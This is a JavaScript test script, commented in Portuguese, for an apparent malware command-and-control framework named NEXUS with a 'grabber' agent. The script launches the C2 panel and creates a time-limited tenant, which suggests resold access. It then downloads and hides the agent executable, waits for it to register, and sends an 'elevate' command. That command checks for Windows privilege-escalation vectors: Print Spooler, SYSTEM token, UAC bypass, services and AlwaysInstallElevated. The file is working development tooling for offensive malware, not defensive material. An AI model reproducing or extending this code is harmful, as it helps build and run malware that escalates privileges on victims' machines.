// language: JavaScript (ESM), file: tools/test-elevate.mjs
// Comando elevate: enumera vetores e tenta token SYSTEM / Spooler. O teste nao
// exige privilegio para passar; exige o contrato do JSON e a enumeracao.
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 9000 + Math.floor(Math.random() * 90);
const TOKEN = 'el' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-elevate-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

let filho = null;
let painel = null;
async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0', NEXUS_VAULT: '0' },
    stdio: 'ignore',
  });
  for (let i = 0; i < 80; i += 1) {
    try { if ((await fetch(`${BASE}/api/status?token=${TOKEN}`)).ok) break; } catch { /* sobe */ }
    await esperar(250);
  }
  const criado = await json('/api/admin/tenant?token=' + TOKEN, {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ action: 'create', name: 'Elevate', days: 30 }),
  });
  check('tenant criado', typeof criado.corpo?.id === 'string');
  if (!criado.corpo?.token) return;
  const exe = path.join(DIR, 'alvo.exe');
  const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
  fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));

  filho = spawn(exe, [], {
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
    stdio: 'ignore', windowsHide: true,
  });
  let id = null;
  for (let i = 0; i < 80; i += 1) {
    await esperar(500);
    const lista = await json('/api/clients?token=' + TOKEN);
    if (lista.corpo?.clients?.length) { id = lista.corpo.clients[0].id; break; }
  }
  check('agente registrou', Boolean(id));
  if (!id) return;

  const cmd = await json('/api/client/command?token=' + TOKEN, {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ client: id, type: 'elevate', payload: {} }),
  });
  const rid = cmd.corpo?.request_id;
  let resultado = null;
  for (let i = 0; i < 80 && rid; i += 1) {
    await esperar(500);
    const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
    if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
  }
  check('elevate respondeu', Boolean(resultado), resultado ? JSON.stringify(resultado).slice(0, 100) : 'sem resposta');
  let dados = resultado && Array.isArray(resultado.vetores) ? resultado : {};
  if (!Array.isArray(dados.vetores)) {
    for (const chave of ['output', 'result', 'data', 'value']) {
      const corpo = resultado?.[chave];
      if (typeof corpo === 'string') {
        try { const o = JSON.parse(corpo); if (o && Array.isArray(o.vetores)) { dados = o; break; } } catch { /* texto */ }
      } else if (corpo && Array.isArray(corpo.vetores)) { dados = corpo; break; }
    }
  }
  check('JSON tem vetores', Array.isArray(dados.vetores), Object.keys(dados).slice(0, 6).join(','));
  if (Array.isArray(dados.vetores)) {
    const nomes = dados.vetores.map((v) => v && v.nome).filter(Boolean);
    check('vetores enumerados', ['spooler', 'token', 'uac_admin', 'servico', 'always_install_elevated'].every((n) => nomes.includes(n)), nomes.join(','));
  }
  check('identidade atual presente', Boolean(dados.antes && typeof dados.antes.user === 'string' && typeof dados.antes.integridade === 'string'));
}

try { await main(); } finally {
  try { if (filho) filho.kill(); } catch { /* saiu */ }
  try { if (painel) painel.kill('SIGKILL'); } catch { /* morreu */ }
  try { await esperar(300); fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
